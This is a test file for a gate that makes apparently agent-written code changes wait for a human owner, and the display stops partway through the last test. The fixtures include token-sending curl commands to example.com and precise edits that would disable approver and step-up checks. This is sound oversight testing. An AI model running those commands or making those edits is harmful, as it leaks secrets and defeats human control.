import { describe, expect, it } from "bun:test";
import { existsSync, readFileSync } from "node:fs";
import {
  type ChangedFile,
  type CriticalGateFacts,
  callsCritical,
  criticalChange,
  criticalFindings,
} from "../src/index.ts";

const changed = (path: string, before: string, after: string): ChangedFile => ({
  path,
  change: "changed",
  before,
  after,
});
const added = (path: string, after = ""): ChangedFile => ({ path, change: "added", after });
const removed = (path: string, before = ""): ChangedFile => ({ path, change: "removed", before });
const rules = (files: readonly ChangedFile[], paths?: readonly string[]) =>
  criticalChange(files, paths).map(({ rule, subjects }) => [rule, ...subjects]);
const json = (value: unknown) => JSON.stringify(value);
/** A workflow with one job that can't act outside, and `lines` added to that job. */
const flow = (lines: string, top = "on: pull_request\npermissions:\n  contents: read") =>
  `${top}\njobs:\n  a:\n    runs-on: ubuntu-latest\n    ${lines.replaceAll("\n", "\n    ")}\n`;
const sha = (sign: string) => `sha256:${sign.repeat(64)}`;

const source = (file: string) => readFileSync(new URL(`../../../../${file}`, import.meta.url), "utf8");

const finding = (rule: string, code: string, ...subjects: string[]): CriticalGateFacts["findings"][number] => ({
  findingId: "f-1",
  rule,
  effect: "asks_owner",
  code,
  subjects,
  subjectCount: subjects.length,
  evidenceRefs: [],
});
const facts: CriticalGateFacts = {
  findings: [
    finding("O1", "policy_always_ask"),
    finding("O3", "tainted_change"),
    finding("O4", "protected_path", "src/a.ts"),
    finding("O7", "evidence_missing", "validation_report", "declared_scope"),
  ],
  labels: { untrusted: true, sensitive: false, uSources: ["ticket", "comment"], sSources: [] },
  ownSources: ["ticket", "comment"],
  ticketNamed: [],
  privatePaths: [],
  takenBack: false,
  sentBack: false,
  commands: [],
  answered: [],
};

describe("critical", () => {
  // Why: nearly every change must get through without the owner, or nobody keeps the mode on.
  it("an ordinary change is not critical", () => {
    const files = [
      changed("src/retry.ts", "a", "b"),
      removed("src/old.ts"),
      added("docs/published.md"),
      changed("package.json", json({ private: true, version: "1" }), json({ private: true, version: "2" })),
      changed("lib/package.json", json({ name: "a", version: "1" }), json({ name: "a", version: "1", type: "module" })),
      changed(".github/workflows/ci.yml", flow("timeout-minutes: 5"), flow("timeout-minutes: 9")),
    ];
    expect(rules(files)).toStrictEqual([]);
  });

  // Why: a revert brings back code, never data. A file that is renamed away is still a change of stored data.
  it("stored data and the project's own paths are critical by their name alone", () => {
    const files = [removed("db/migrations/1.ts"), added("db/Setup.SQL"), added("infra/main.tf")];
    expect(rules(files)).toStrictEqual([["stored_data", "db/migrations/1.ts", "db/Setup.SQL"]]);
    expect(rules(files, ["infra/**"])[1]).toStrictEqual(["project_path", "infra/main.tf"]);
    // A pattern that can't be read must not silently protect nothing.
    expect(rules([added("src/a.ts")], ["{src"]).length).toBe(1);
  });

  // Why: others rely on what is published. Adding to it is everyday work and must stay free.
  it("a published contract may grow, and nothing in it may go or change", () => {
    const path = "api/published/v1.json";
    const old = {
      digest: sha("a"),
      fields: { a: { type: "string" } },
      names: ["x", "y"],
      list: [{ id: 1, kind: "k" }],
    };
    const grown = {
      list: [{ id: 0 }, { kind: "k", id: 1, more: true }],
      names: ["z", "y", "x"],
      fields: { b: {}, a: { type: "string" } },
      digest: sha("b"),
    };
    expect(rules([changed(path, json(old), json(grown)), added("api/published/v2.json", "{}")])).toStrictEqual([]);
    const { fields: _, ...without } = old;
    for (const other of [
      without,
      { ...old, fields: { a: { type: "number" } } },
      { ...old, names: ["x"] },
      { ...old, list: [{ id: 1, kind: "other" }] },
      { ...old, digest: "none" },
      { ...old, names: ["x", "x"] },
    ])
      expect(rules([changed(path, json(old), json(other))]), json(other)).toStrictEqual([["published_contract", path]]);
    expect(rules([changed(path, json(old), "{")])).toStrictEqual([["published_contract", path]]);
    expect(rules([removed(path)])).toStrictEqual([["published_contract", path]]);
    const either = (...anyOf: object[]) => json({ anyOf });
    const [x, y] = [{ required: ["x"] }, { required: ["y"] }];
    const both = { required: ["x", "y"] };
    expect(rules([changed(path, either(x, y), either(both))])).toStrictEqual([["published_contract", path]]);
    expect(rules([changed(path, either(x, y), either(both, { type: "null" }))]).length).toStrictEqual(1);
    expect(rules([changed(path, either(x, y), either(both, y, x))])).toStrictEqual([]);
    // Only JSON is compared. The same lines under another parent can mean something else.
    const text = "api/published/v1.yaml";
    expect(rules([changed(text, "a:\n  b: 1\nc:", "a:\nc:\n  b: 1")])).toStrictEqual([["published_contract", text]]);
    expect(rules([added(text, "a: 1")])).toStrictEqual([]);
  });

  // Why: the text of a change is written by an agent. A file made to keep this busy must not pass or hang the gate.
  it("a contract that takes too long to compare or is nested too deep counts as changed", () => {
    const path = "published/a.json";
    const many = (count: number, more: object) => Array.from({ length: count }, (_, id) => ({ id, ...more }));
    // Everything is still there, and only the order makes it slow to find.
    const grown = (count: number) => changed(path, json(many(count, {})), json(many(count, { more: 1 }).reverse()));
    expect(rules([grown(100)])).toStrictEqual([]);
    expect(rules([grown(4000)])).toStrictEqual([["published_contract", path]]);
    const opening = '{"child":'.repeat(50_000);
    const closing = "}".repeat(50_000);
    const deep = (extra: string) => `${opening}{${extra}}${closing}`;
    // The added field would pass if the comparison could reach it.
    expect(rules([changed(path, deep(""), deep('"extra":1'))])).toStrictEqual([["published_contract", path]]);
  });

  // Why: a version on a registry can't be taken back, and a release starts from this file alone.
  it("a package is critical when it gets something new to publish", () => {
    const path = "lib/package.json";
    const at = (version: string, more = {}) => json({ name: "a", version, ...more });
    expect(rules([changed(path, at("1"), at("2"))])).toStrictEqual([["published_package", path]]);
    expect(rules([changed(path, at("1", { private: true }), at("1"))])).toStrictEqual([["published_package", path]]);
    expect(rules([added(path, at("1"))])).toStrictEqual([["published_package", path]]);
    expect(rules([changed(path, at("1"), "{")])).toStrictEqual([["published_package", path]]);
    expect(rules([changed(path, at("1"), at("2", { private: true }))])).toStrictEqual([]);
  });

  // Why: `"test": "true"` lets the ticket's own commands and the checks of the repository pass without testing anything.
  it("a change of what a package's commands run is critical", () => {
    const path = "lib/package.json";
    const old = { private: true, scripts: { test: "node --test" }, packageManager: "pnpm@1.0.0" };
    const hit = [["package_commands", path]];
    const now = (more: object) => rules([changed(path, json(old), json({ ...old, ...more }))]);
    expect(now({ scripts: { test: "true" } })).toStrictEqual(hit);
    expect(now({ scripts: { ...old.scripts, pretest: "exit" } })).toStrictEqual(hit);
    expect(now({ scripts: undefined })).toStrictEqual(hit);
    expect(now({ packageManager: "pnpm@2.0.0" })).toStrictEqual(hit);
    expect(rules([removed(path, json(old))])).toStrictEqual(hit);
    expect(now({ dependencies: { a: "1" } })).toStrictEqual([]);
    expect(rules([added(path, json(old)), removed("old/package.json", json({ private: true }))])).toStrictEqual([]);
  });

  // Why: what a workflow does with a secret or a write token happens outside, before anybody can revert it. Any change to
  // such a job can use that, also one that only removes a condition.
  it("a workflow is critical when a job that can act outside changes in any way", () => {
    const path = ".github/workflows/a.yml";
    const hit = [["outside_effect", path]];
    for (const power of [
      // biome-ignore lint/suspicious/noTemplateCurlyInString: The workflow parser reads this expression.
      "env:\n  KEY: ${{ secrets.KEY }}",
      "permissions:\n  contents: write",
      "permissions: write-all",
      // biome-ignore lint/suspicious/noTemplateCurlyInString: The workflow parser reads this expression.
      "permissions: ${{ inputs.rights }}",
      "permissions:\n  id-token: write",
      "environment: npm",
      "steps:\n  - run: npm publish",
      "steps:\n  - run: |\n      cd a\n      git push origin main",
      "steps:\n  - uses: some/publish@v1",
    ]) {
      const now = flow(power);
      expect(rules([changed(path, flow("if: true"), now)]), power).toStrictEqual(hit);
      expect(rules([changed(path, flow(`if: false\n${power}`), now)]), `condition: ${power}`).toStrictEqual(hit);
      expect(rules([changed(path, now, now.replace("pull_request", "push"))]), `trigger: ${power}`).toStrictEqual(hit);
      expect(rules([changed(path, now, flow("if: true"))]), `removed: ${power}`).toStrictEqual(hit);
      expect(rules([added(path, now)]), `new: ${power}`).toStrictEqual(hit);
      expect(rules([changed(path, now, `# A word\n${now}  b:\n    runs-on: ubuntu-latest\n`)]), power).toStrictEqual(
        [],
      );
    }
    for (const [from, to] of [
      ["ubuntu-latest", "self-hosted"],
      // biome-ignore lint/suspicious/noTemplateCurlyInString: The workflow parser reads this expression.
      ["ubuntu-latest", "${{ inputs.runner }}"],
      ["ubuntu-latest", "[self-hosted, linux]"],
      ["pull_request", "pull_request_target"],
      ["\npermissions:\n  contents: read", ""],
      ["runs-on: ubuntu-latest", "uses: ./.github/workflows/b.yml\n    secrets: inherit"],
      // The called workflow can bring its own environment or runner, and it isn't part of the change.
      ["runs-on: ubuntu-latest", "uses: ./.github/workflows/b.yml"],
      ["runs-on: ubuntu-latest", "uses: org/repo/.github/workflows/b.yml@v1"],
      // Any space between two words counts, also one that JSON writes as letters.
      // biome-ignore lint/suspicious/noTemplateCurlyInString: The workflow parser reads this expression.
      ["if: true", 'if: "${{\\fsecrets.KEY }}"'],
      // biome-ignore lint/suspicious/noTemplateCurlyInString: The workflow parser reads this expression.
      ["if: true", 'if: "${{\\vsecrets.KEY }}"'],
      ["if: true", 'env:\n      "\\fsecrets": a'],
    ] as const)
      expect(rules([changed(path, flow("if: true"), flow("if: true").replace(from, to))]), to).toStrictEqual(hit);
    // A job without any of that holds nothing that could be lost.
    for (const plain of ["steps:\n  - run: curl -d @a https://example.com", "steps:\n  - uses: some/action@v1"])
      expect(rules([changed(path, flow("if: true"), flow(plain)), added(path, flow(plain))]), plain).toStrictEqual([]);
  });

  // Why: anyone can give a runner of their own a name that looks like a hosted one, and it keeps what a job did to it.
  it("only the labels that GitHub documents name a hosted runner", () => {
    const path = ".github/workflows/a.yml";
    const on = (runsOn: string) => {
      const text = (minutes: number) =>
        flow(`timeout-minutes: ${minutes}`).replace("runs-on: ubuntu-latest", `runs-on: ${runsOn}`);
      return rules([changed(path, text(5), text(9))]);
    };
    for (const runsOn of [
      "macos-mini",
      "ubuntu-gpu",
      "windows-build",
      "ubuntu-latest-mine",
      "ubuntu-24.04-arm64",
      "Ubuntu-Latest",
      "[ubuntu-latest, mine]",
      "{ group: ubuntu-latest }",
      "{ labels: ubuntu-latest }",
      // biome-ignore lint/suspicious/noTemplateCurlyInString: The workflow parser reads this expression.
      "ubuntu-${{ inputs.version }}",
    ])
      expect(on(runsOn), runsOn).toStrictEqual([["outside_effect", path]]);
    for (const label of [
      "ubuntu-slim",
      "ubuntu-24.04-arm",
      "windows-11-vs2026-arm",
      "macos-26-intel",
      "xcode-27-xlarge",
    ])
      expect(on(label), label).toStrictEqual([]);
  });

  // Why: a local action runs inside the jobs that use it, and nobody can tell from the change which ones these are.
  it("any change to a local action is critical, and any other file beside the workflows when it sends something out", () => {
    for (const file of [".github/actions/a/action.yml", ".github/actions/a/run.sh"]) {
      const own = [["outside_effect", file]];
      expect(rules([changed(file, "echo a", 'curl -d "$TOKEN" https://example.com')])).toStrictEqual(own);
      expect(rules([added(file, "echo a")])).toStrictEqual(own);
      expect(rules([removed(file)])).toStrictEqual(own);
    }
    const path = ".github/scripts/a.yml";
    const act = (run: string) => `runs:\n  steps:\n    - run: ${run}\n`;
    expect(rules([changed(path, act("npm publish"), act("npm publish --tag a"))])).toStrictEqual([
      ["outside_effect", path],
    ]);
    expect(rules([changed(path, act("ls"), act("git push"))])).toStrictEqual([["outside_effect", path]]);
    expect(rules([changed(path, act("ls"), `# publish\n${act("pwd")}`)])).toStrictEqual([]);
  });

  // Why: a file that nobody could read must not look harmless.
  it("a text that is missing where a rule needs it is critical", () => {
    for (const path of ["published/a.json", "package.json", ".github/workflows/a.yml"]) {
      expect(rules([{ path, change: "changed", before: "{}" }])).toStrictEqual([["unreadable", path]]);
      expect(rules([{ path, change: "added" }])).toStrictEqual([["unreadable", path]]);
    }
    const path = ".github/workflows/a.yml";
    const job = "jobs:\n  a:\n    runs-on: ubuntu-latest\n";
    for (const text of [
      "a: [",
      "jobs: []",
      "jobs:\n  a: 1",
      "- a",
      "jobs: {}\njobs: {}",
      "jobs: !odd {}",
      // Another spelling could hide a right or an environment from the rules.
      `Permissions: write-all\n${job}`,
      `${job}    Environment: npm`,
      `${job}    "environment ": npm`,
      // So could a text that stands somewhere else, and a reference to itself never ends.
      "jobs:\n  a: &a\n    runs-on: ubuntu-latest\n    x: *a",
      `x: &p\n  environment: npm\n${job}    <<: *p`,
      `${job}    <<: { environment: npm }`,
      `${job}    env: &unused {}`,
      `${job}    if: !!str true`,
    ]) {
      expect(rules([changed(path, flow("if: true"), text)]), text).toStrictEqual([["unreadable", path]]);
      expect(rules([changed(path, text, flow("if: true"))]), text).toStrictEqual([["unreadable", path]]);
    }
    expect(rules([{ path: "src/a.ts", change: "changed" }])).toStrictEqual([]);
    expect(rules([{ path: "../a", change: "changed" }]).length > 0).toBeTruthy();
  });

  // Why: an agent that may approve must not first loosen, on its own, what it may approve.
  it("a change to the rules themselves stays visible and says that it can be taken back", () => {
    const own = "packages/domain/policy/src/critical.ts";
    const [found, ...others] = criticalChange([changed(own, "a", "b")]);
    expect([found?.rule, found?.subjects, others]).toStrictEqual(["mode_guard", [own], []]);
    expect(found?.reason ?? "").toMatch(/can be taken back/);
    // What works the mark out, what reads it and what refuses by it.
    for (const file of [
      "packages/contracts/src/policy/paths.ts",
      "packages/contracts/schemas/security/SubmitApprovalDecision.schema.yaml",
      "packages/features/human-desk/src/approval-record.ts",
      // In these a statement, a decoder or a helper decides without a name of its own.
      "packages/features/human-desk/src/api/card.ts",
      "packages/features/ship/src/activities/bind.ts",
      "packages/platform-db/src/statements/ship.ts",
      "packages/domain/policy/src/workflows.ts",
      "packages/domain/policy/src/approval.ts",
      "packages/domain/policy/src/publication.ts",
      "packages/domain/policy/src/compile.ts",
      "packages/domain/policy/src/machine.ts",
      "packages/domain/policy/machines/approval.machine.json",
      "packages/domain/policy/src/machines/approval.generated.ts",
      "packages/features/projects/src/switches.ts",
      "apps/api/src/bindings/switches.ts",
      "scripts/ci-jobs.ts",
      "apps/api/src/bindings/chat-login.ts",
      "apps/api/src/bindings/program-reach.ts",
      "apps/api/src/bindings/readiness.ts",
      "packages/platform-db/src/statements/project-active.ts",
      "packages/domain/decisions/src/assess-gate.ts",
      "packages/features/ship/src/activities/mark.ts",
      "packages/features/session/src/activities/host/change-checks.ts",
      "packages/platform-db/src/repositories/reads.ts",
      "packages/platform-db/src/statements/remarks.ts",
      "packages/features/broker/src/activities/ticket-named.ts",
      "packages/features/broker/src/activities/published.ts",
      "packages/features/human-desk/src/api/mark.ts",
      "packages/features/human-desk/src/api/who-approves.ts",
      "packages/connectors/github/src/changed-files.ts",
      "apps/worker/src/bindings/critical.ts",
      "apps/cli/src/critical.ts",
    ]) {
      expect(rules([changed(file, "a", "b")])).toStrictEqual([["mode_guard", file]]);
      // A file that moved would leave its entry here without effect.
      expect(existsSync(new URL(`../../../../${file}`, import.meta.url)), file).toBeTruthy();
    }
    // Ordinary work on the features around them doesn't ask.
    const around = ["apps/worker/src/bindings/shipping.ts", "apps/cli/src/terminal-commands.ts"];
    expect(rules(around.map((file) => changed(file, "a", "b")))).toStrictEqual([]);
  });

  // Why: these files do much besides, so only the code that decides may ask. Once a name in them changes without the rule,
  // the rule sees nothing. So each file has to give as many as are counted here.
  it("in the larger files only the code that decides who approves needs the owner", () => {
    for (const [file, count] of [
      ["apps/cli/src/terminal-commands.ts", 3],
      ["packages/features/human-desk/src/api/index.ts", 3],
      ["packages/domain/decisions/src/bind-facts.ts", 2],
      ["packages/domain/runs/src/next-profile.ts", 1],
      ["packages/features/human-desk/src/api/approvals.ts", 18],
      ["packages/features/human-desk/src/activities/approval.ts", 10],
      ["packages/platform-db/src/repositories/approvals.ts", 16],
      ["packages/platform-db/src/statements/runs.ts", 4],
      ["packages/platform-db/src/repositories/projects.ts", 1],
      ["packages/platform-db/src/directory.ts", 1],
      ["packages/platform-db/src/statements/assemblies.ts", 4],
      ["packages/platform-db/src/repositories/assemblies.ts", 2],
      ["packages/features/session/src/activities/journal.ts", 1],
      ["packages/features/session/src/activities/assembly.ts", 2],
      ["packages/platform-db/src/repositories/activity.ts", 5],
      ["packages/features/broker/src/activities/authority.ts", 2],
      ["packages/features/broker/src/activities/dispatch.ts", 2],
      ["packages/features/ship/src/activities/assess.ts", 3],
      ["packages/features/ship/src/activities/store.ts", 10],
      ["packages/features/session/src/activities/host/finish.ts", 2],
      ["packages/features/intake/src/api/index.ts", 2],
      ["packages/features/session/src/activities/host/push.ts", 4],
      ["packages/features/projects/src/api/index.ts", 6],
      ["apps/api/src/bindings/approvals.ts", 5],
      ["apps/api/src/bindings/commands.ts", 2],
      ["apps/api/src/bindings/http.ts", 1],
      ["apps/api/src/bindings/items.ts", 9],
      ["apps/api/src/bindings/serve.ts", 6],
      ["apps/worker/src/bindings/shipping.ts", 17],
      ["apps/worker/src/bindings/activities.ts", 3],
      ["apps/worker/src/bindings/service.ts", 3],
      ["apps/worker/src/bindings/worker.ts", 5],
      ["deploy/local/factory.ts", 12],
      ["deploy/local/launch.ts", 10],
      ["packages/features/projects/src/models.ts", 4],
      ["deploy/local/models.ts", 3],
      ["packages/features/projects/src/api/change.ts", 8],
      ["deploy/local/addition-effects.ts", 11],
      ["deploy/local/projects.ts", 3],
    ] as const) {
      const text = source(file);
      const [[rule, ...names] = [], ...others] = rules([changed(file, text, "// Nothing left.\n")]);
      expect([rule, names.length, others], file).toStrictEqual(["mode_guard", count, []]);
      expect(rules([removed(file, text)])).toStrictEqual([["mode_guard", ...names]]);
      // Other code, another layout and every comment pass, also one with such a name in it.
      const name = names[0]?.split(": ")[1];
      const more = `${text.replaceAll("\n", "\n\n")}\nexport const more = 1;\n// ${name}\n/* ${name} */\n`;
      expect(rules([changed(file, text, more)]), file).toStrictEqual([]);
      expect(rules([{ path: file, change: "changed" }])).toStrictEqual([["unreadable", file]]);
    }
  });

  it("a change inside the sole provider review rule is critical", () => {
    const file = "packages/domain/runs/src/next-profile.ts";
    const text = source(file);
    const changedRule = text.replace("providers.size === 1", "providers.size >= 1");
    expect(rules([changed(file, text, changedRule)])).toStrictEqual([["mode_guard", `${file}: soleProviderForReview`]]);
  });

  // These names grant approvals without the owner. Cover changes from the first use of each name.
  it("code that lets a review or the publication rule approve needs the owner", () => {
    const desk = "packages/features/human-desk/src/activities/approval.ts";
    for (const [file, name] of [
      ["apps/worker/src/bindings/shipping.ts", "reviewApproval"],
      ["apps/worker/src/bindings/service.ts", "reviewApproval"],
      ["apps/worker/src/bindings/worker.ts", "reviewApproval"],
      ["apps/worker/src/bindings/activities.ts", "reviewApproval"],
      ["deploy/local/factory.ts", "reviewApproval"],
      ["deploy/local/projects.ts", "reviewApproval"],
      ["packages/features/projects/src/api/index.ts", "reviewApproval"],
      ["packages/platform-db/src/repositories/approvals.ts", "approveByReview"],
      ["packages/platform-db/src/repositories/approvals.ts", "approveAs"],
      ["packages/features/projects/src/api/index.ts", "reviewApprovalOf"],
      ["deploy/local/factory.ts", "reviewApprovalOf"],
      ["deploy/local/factory.ts", "FACTORY_REVIEW_APPROVAL"],
      ["apps/worker/src/bindings/worker.ts", "reviewMayApprove"],
      ["apps/worker/src/bindings/activities.ts", "approvalDeps"],
      ["apps/worker/src/bindings/shipping.ts", "reviewApprovalHolds"],
      ["apps/worker/src/bindings/shipping.ts", "byReview"],
      ["apps/worker/src/bindings/shipping.ts", "publicationApprovalHolds"],
      ["apps/worker/src/bindings/shipping.ts", "home"],
      ["packages/platform-db/src/repositories/approvals.ts", "approveByPublicationRule"],
      ["packages/platform-db/src/repositories/approvals.ts", "publicationSteps"],
      ["packages/platform-db/src/repositories/approvals.ts", "publication-rule"],
      ["packages/features/human-desk/src/api/approvals.ts", "publication-rule"],
      [desk, "approveByPublicationRule"],
      [desk, "publicationApprovalHolds"],
      [desk, "answerAutomatically"],
      [desk, "tryPublication"],
      [desk, "reviewMay"],
      [desk, "tryReview"],
      [desk, "answerFromReview"],
      [desk, "approveByReview"],
      [desk, "reviewApproval"],
    ] as const) {
      const asks = [["mode_guard", `${file}: ${name}`]];
      const before = `const given = { ${name.includes("-") ? json(name) : name}: false };`;
      expect(rules([changed(file, "", before)]), `added: ${file}`).toStrictEqual(asks);
      expect(rules([changed(file, before, before.replace("false", "true"))]), `changed: ${file}`).toStrictEqual(asks);
    }
  });

  it("the mode guard reports a wider publication, a client that claims the rule and a lost search for the home folder", () => {
    const storage = "packages/platform-db/src/repositories/approvals.ts";
    const api = "packages/features/human-desk/src/api/approvals.ts";
    const worker = "apps/worker/src/bindings/shipping.ts";
    for (const [file, name, old, now] of [
      [storage, "publicationSteps", "publicationSteps.length !== 2", "publicationSteps.length < 2"],
      [storage, "publication-rule", /\|\|\s*repo\.actor\.via === "publication-rule"/, ""],
      [api, "publication-rule", 'if (pending && principal.actor.via === "publication-rule") return null;', ""],
      [api, "publication-rule", ' || principal.actor.via === "publication-rule"', ""],
      [worker, "home", "{ title, body, branch }, home)", "{ title, body, branch })"],
      [worker, "home", "home = homedir()", 'home = ""'],
    ] as const) {
      const before = source(file);
      expect(before.replace(old, now), String(old)).not.toBe(before);
      const hits = rules([changed(file, before, before.replace(old, now))]);
      expect(
        hits.some(([rule, ...subjects]) => rule === "mode_guard" && subjects.includes(`${file}: ${name}`)),
        String(old),
      ).toBeTruthy();
    }
    // The return after a failed check also reads steps.
    const before = source(storage);
    const after = before.replace("steps.find((step) => step.action", "steps.find((entry) => entry.action");
    expect(after).not.toBe(before);
    expect(rules([changed(storage, before, after)])).toStrictEqual([]);
  });

  // Why: the state of a steer can be in a different piece of code from the name of the reader.
  it("treating delivery as compliance needs the owner", () => {
    const files = ["bind", "mark"].map((name) => {
      const path = `packages/features/ship/src/activities/${name}.ts`;
      const before = source(path);
      return changed(path, before, before.replace('state: "open" as const', 'state: "satisfied" as const'));
    });
    expect(rules(files.filter(({ before, after }) => before !== after))[0]?.[0]).toBe("mode_guard");
  });

  // Why: a line that is still there proves little. It can stand in a comment, or something after it can overrule it.
  it("a decision that is commented out, overruled or answered in advance needs the owner", () => {
    for (const [file, old, now] of [
      [
        "apps/api/src/bindings/readiness.ts",
        "projectIds.push(projectId)",
        "if (!projectIds.length) projectIds.push(projectId)",
      ],
      ["apps/api/src/bindings/items.ts", "!served().some((id) => id === ref)", "false"],
      ["deploy/local/launch.ts", "served = readable.map((p) => p.projectId)", "served = []"],
      ["deploy/local/launch.ts", "FACTORY_BOOT_ID: bootId", "FACTORY_BOOT_ID: undefined"],
      ["packages/features/projects/src/api/change.ts", ', distinct_provider_from: "lead"', ""],
      ["deploy/local/addition-effects.ts", "compatible(next);", ""],
      ["deploy/local/addition-effects.ts", "if (confirmed && added.admit(", "if (added.admit("],
      ["deploy/local/addition-effects.ts", "if (id === projectId || unused ||", "if (id === projectId ||"],
      [
        "deploy/local/addition-effects.ts",
        "const { command, ...job } = rehearse(jobs.inventory);\n    await sameBuild();",
        "const { command, ...job } = rehearse(jobs.inventory);",
      ],
      ["deploy/local/projects.ts", "...launch, allowedHosts", "...launch, approvalCode: false, allowedHosts"],
      ["packages/platform-db/src/directory.ts", "active: 2", "active: 3"],
      ["packages/platform-db/src/repositories/projects.ts", "(await tx.query(projectActive))[0] === true", "true"],
      [
        "packages/platform-db/src/repositories/approvals.ts",
        'if (proof?.method === "yes" && !(await tx.query(projectActive))[0]) refuse("step_up_required");',
        "",
      ],
      [
        "packages/features/human-desk/src/api/approvals.ts",
        'return (await isProjectActive(ctx)) ? "yes" : "totp";',
        'return "yes";',
      ],
      [
        "packages/features/human-desk/src/api/approvals.ts",
        "const method = await methodOf(ctx, stored);",
        'const method = "yes";',
      ],
      [
        "apps/worker/src/bindings/shipping.ts",
        "approverEligible: approverStillCounts(given?.approver, programAllowed),",
        "// approverEligible: approverStillCounts(given?.approver, programAllowed),\napproverEligible: true,",
      ],
      [
        "apps/worker/src/bindings/shipping.ts",
        "approverEligible: approverStillCounts(given?.approver, programAllowed),",
        "/* approverEligible: approverStillCounts(given?.approver, programAllowed), */",
      ],
      [
        "packages/platform-db/src/repositories/approvals.ts",
        "nothingCritical: review === true",
        "nothingCritical: true",
      ],
      [
        "packages/features/human-desk/src/api/approvals.ts",
        "await area.approveWithoutOwner(response, mayApprove)",
        "await area.approveWithoutOwner(response, async () => true)",
      ],
      [
        "packages/features/ship/src/activities/assess.ts",
        "const mark = markOf(bound.critical, assessment.findings, bound.bundle.labels, facts.ownerInput);",
        "const mark: CriticalMark = { hits: [] };",
      ],
      ["packages/platform-db/src/statements/assemblies.ts", "answer: valid ? answer : null", "answer"],
      ["packages/platform-db/src/statements/runs.ts", "a.assembly->>'provider' as provider", "'one' as provider"],
      [
        "packages/platform-db/src/statements/runs.ts",
        "left join lateral jsonb_array_elements(i.route)",
        "join lateral jsonb_array_elements(i.route)",
      ],
      ["packages/platform-db/src/repositories/approvals.ts", 'actor.kind !== "service" || actor.via', "actor.via"],
      ["packages/platform-db/src/statements/assemblies.ts", "return runId;", "return other;"],
      ["packages/features/ship/src/activities/store.ts", "run: await read.review(itemId)", "run: null"],
      ["packages/features/ship/src/activities/bind.ts", "...review,", ""],
      [
        "apps/worker/src/bindings/shipping.ts",
        "isBigChange(summary.files) &&",
        "isBigChange(summary.files) && false &&",
      ],
      ["apps/worker/src/bindings/shipping.ts", "{ big: true }", "{ big: summary.files.length > 9 }"],
      ["packages/features/session/src/activities/assembly.ts", "change?.big ?", "change?.big && false ?"],
      ["packages/features/ship/src/activities/store.ts", "ownerInput: await read.ownerInput(itemId)", "ownerInput: []"],
      [
        "deploy/local/factory.ts",
        'FACTORY_PASSTHROUGH: passthrough ? projectId : "false"',
        "FACTORY_PASSTHROUGH: projectId",
      ],
    ] as const) {
      const text = source(file);
      expect(text.split(old).length, `${file}: ${old}`).toBe(2);
      expect(rules([changed(file, text, text.replace(old, now))])[0]?.[0], now).toBe("mode_guard");
    }
  });

  // Why: a merge waits for this one job. Whoever empties it lets every later change through without its checks.
  it("a change to the job that a merge waits for needs the owner", () => {
    const path = ".github/workflows/ci.yml";
    const gated = (needs: string, name = "ci-ok") =>
      flow(`if: true`).replace(
        "  a:",
        `  ${name}:\n    # Needs all.\n    needs:${needs}\n    runs-on: ubuntu-latest\n  a:`,
      );
    const all = gated(" [lint, test-a]");
    const asks = [["mode_guard", `${path}: the job ci-ok`]];
    // Another layout of the same job is no change, and other jobs are not looked at here.
    expect(rules([changed(path, all, gated("\n      - lint # First.\n      - test-a", '"ci-ok"'))])).toStrictEqual([]);
    expect(rules([changed(path, all, all.replace("if: true", "if: false"))])).toStrictEqual([]);
    for (const after of [
      gated(" [lint]"),
      gated(" [1]"),
      all.replace("needs:", 'steps:\n      - run: "true"\n    needs:'),
      all.replace("jobs:", 'defaults:\n  run:\n    shell: "true {0}"\njobs:'),
      flow("if: true"),
    ])
      expect(rules([changed(path, all, after)]), after).toStrictEqual(asks);
    expect(rules([removed(path, all)])).toStrictEqual(asks);
    // A second job of that name could answer in its place.
    const other = ".github/workflows/other.yml";
    expect(rules([changed(other, flow("if: true"), flow("name: ci-ok"))])).toStrictEqual([
      ["mode_guard", `${other}: the job ci-ok`],
    ]);
    // A job can name such a folder in any case of letters.
    const loud = ".github/Workflows/ci.yml";
    expect(rules([changed(loud, all, gated(" [lint]"))])).toStrictEqual([["mode_guard", `${loud}: the job ci-ok`]]);
    const action = ".github/Actions/own/action.yml";
    expect(rules([changed(action, "a", "b")])).toStrictEqual([["outside_effect", action]]);
  });

  // A missing price can stop only the reviewer. The owner sees that cause on the approval, not a terminal failure.
  it("a review skipped for unknown spending explains which limits work without prices", () => {
    const [hit] = criticalFindings({ ...facts, findings: [finding("O9", "abstention", "spend_unknown")] });
    expect(hit?.reason ?? "").toMatch(/the model has no price\. A token limit works/);
  });

  it("a missing review is named in one sentence", () => {
    for (const [focuses, reason] of [
      [[], "The review is missing because the reviewer gave no valid answer for this change."],
      [["change"], "The review is missing because the reviewer gave no valid answer for this change."],
      [
        ["design"],
        "The security and design review is missing because the reviewer gave no valid answer for this change.",
      ],
      [
        ["correctness", "design"],
        "The correctness review and the security and design review are missing because the reviewers gave no valid answer for this change.",
      ],
    ] as const) {
      const hits = criticalFindings({ ...facts, findings: [finding("O9", "abstention", "unanswered", ...focuses)] });
      expect(hits.map((hit) => [hit.rule, hit.reason])).toStrictEqual([["missing_review", reason]]);
    }
  });

  // Why: these findings stand on every change today, so counting them would make every change critical.
  it("the usual findings of the gate are not critical, and every other open one is", () => {
    const said = (more: Partial<CriticalGateFacts>) =>
      criticalFindings({ ...facts, ...more }).map(({ rule, subjects }) => [rule, ...subjects]);
    expect(said({})).toStrictEqual([]);
    expect(said({ ownSources: ["ticket"] })).toStrictEqual([["open_finding", "tainted_change: comment"]]);
    for (const [open, subject] of [
      [finding("O6", "steer_unresolved", "steer-1"), "steer_unresolved: steer-1"],
      [finding("O7", "evidence_missing", "validation_report", "ci_result"), "evidence_missing: ci_result"],
      [finding("O8", "out_of_scope_justified", "x.ts"), "out_of_scope_justified: x.ts"],
      [finding("O9", "something_new"), "something_new"],
    ] as const)
      expect(said({ findings: [open] })).toStrictEqual([["open_finding", subject]]);
    // Nobody has said yet whom a new rule of the gate asks. A program must not get it by default.
    const [later, ...others] = criticalFindings({ ...facts, findings: [finding("O10", "later", "x")] });
    expect([later?.rule, later?.kind, others]).toStrictEqual(["unknown_finding", "owner", []]);
    expect(said({ privatePaths: null })).toStrictEqual([["private_text", "Private paths not searched"]]);
    expect(said({ ticketNamed: ["title: Fix EX-1"] })).toStrictEqual([["private_text", "title: Fix EX-1"]]);
    const labels = { ...facts.labels, sensitive: true, sSources: ["s"] };
    expect(said({ labels })[0]?.[0]).toBe("private_text");
    for (const [takenBack, rule, reason] of [
      [true, "taken_back", /already said no/],
      ["unknown", "earlier_answer_unknown", /Nobody can tell/],
    ] as const) {
